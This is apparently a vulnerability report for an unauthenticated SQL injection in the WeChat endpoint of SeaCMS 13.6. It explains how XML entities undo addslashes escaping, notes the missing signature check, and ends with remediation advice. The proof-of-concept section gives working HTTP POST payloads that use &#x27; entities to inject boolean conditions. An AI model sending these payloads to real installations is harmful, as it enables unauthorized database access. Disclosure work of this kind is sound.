# SeaCMS 13.6 WeChat Module XML Entity SQL Injection

## Submission Fields

- Vendor: SeaCMS
- Product: SeaCMS
- Affected version: 13.6, verified when the WeChat module is enabled
- Component: `weixin/index.php`, `data/admin/weixin.php`
- Vulnerability class: SQL Injection; Missing Signature Verification
- CWE: CWE-89, CWE-345
- Suggested CVSS v3.1: 6.5, `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
- Authentication required: No
- User interaction: None
- Remote attack vector: Yes
- Default exposure note: The remote default configuration had `isopen` set to `n`. The vulnerability is reachable after the WeChat module is enabled.

## Description

SeaCMS 13.6 WeChat message handling does not verify the WeChat signature for normal message POST requests. When the module is enabled, an unauthenticated remote user can post XML directly to `weixin/index.php`.

The code applies `addslashes()` to the raw XML body and then parses it with `simplexml_load_string()`. XML character entities such as `&#x27;` are decoded during XML parsing, restoring single quotes after the escaping step. The decoded message content is concatenated into a `LIKE` SQL query, causing SQL injection.

## Root Cause

`seacms/weixin/index.php:62`:

```php
$postStr = addslashes(file_get_contents('php://input'));
```

`seacms/weixin/index.php:65`:

```php
$postObj = simplexml_load_string($postStr, 'SimpleXMLElement', LIBXML_NOCDATA);
```

`seacms/weixin/index.php:112`:

```php
$sql = "SELECT * FROM `sea_data` WHERE `v_name` like '%".$keyword."%'  LIMIT 0 ,".sql_num."";
```

Signature verification is only applied in the `echostr` branch; normal message POSTs enter `responseMsg()` directly.

## Proof of Concept

Normal miss:

```http
POST /weixin/index.php HTTP/1.1
Host: <target>
Content-Type: text/xml

<xml><ToUserName>to</ToUserName><FromUserName>from</FromUserName><CreateTime>1</CreateTime><MsgType>text</MsgType><Content>NO_SUCH_D003_REMOTE</Content></xml>
```

Boolean-true injection using XML entities:

```http
POST /weixin/index.php HTTP/1.1
Host: <target>
Content-Type: text/xml

<xml><ToUserName>to</ToUserName><FromUserName>from</FromUserName><CreateTime>1</CreateTime><MsgType>text</MsgType><Content>NO_SUCH_D003_REMOTE&#x27; OR &#x27;1&#x27; LIKE &#x27;1</Content></xml>
```

Boolean-false control:

```http
POST /weixin/index.php HTTP/1.1
Host: <target>
Content-Type: text/xml

<xml><ToUserName>to</ToUserName><FromUserName>from</FromUserName><CreateTime>1</CreateTime><MsgType>text</MsgType><Content>NO_SUCH_D003_REMOTE&#x27; AND &#x27;1&#x27; LIKE &#x27;2</Content></xml>
```

## Observed Result

With the WeChat module temporarily enabled on the authorized test instance:

- The normal miss returned the configured no-result response.
- The boolean-true payload returned multiple video results, including `REMOTE_AUDIT_VOD` and `REMOTE_AUDIT_OTHER`.
- The boolean-false payload returned the no-result response.

This confirms unauthenticated SQL condition control through XML entity decoding.

## Expected Result

The WeChat endpoint should reject unauthenticated message POSTs and should not concatenate parsed XML content into SQL.

## Remediation

- Verify WeChat `signature`, `timestamp`, and `nonce` before processing every POST message.
- Parse XML first, then pass values to parameterized SQL queries.
- Do not use `addslashes()` as SQL injection protection.
- Avoid decoding transformations before SQL concatenation, or better, remove SQL concatenation entirely.
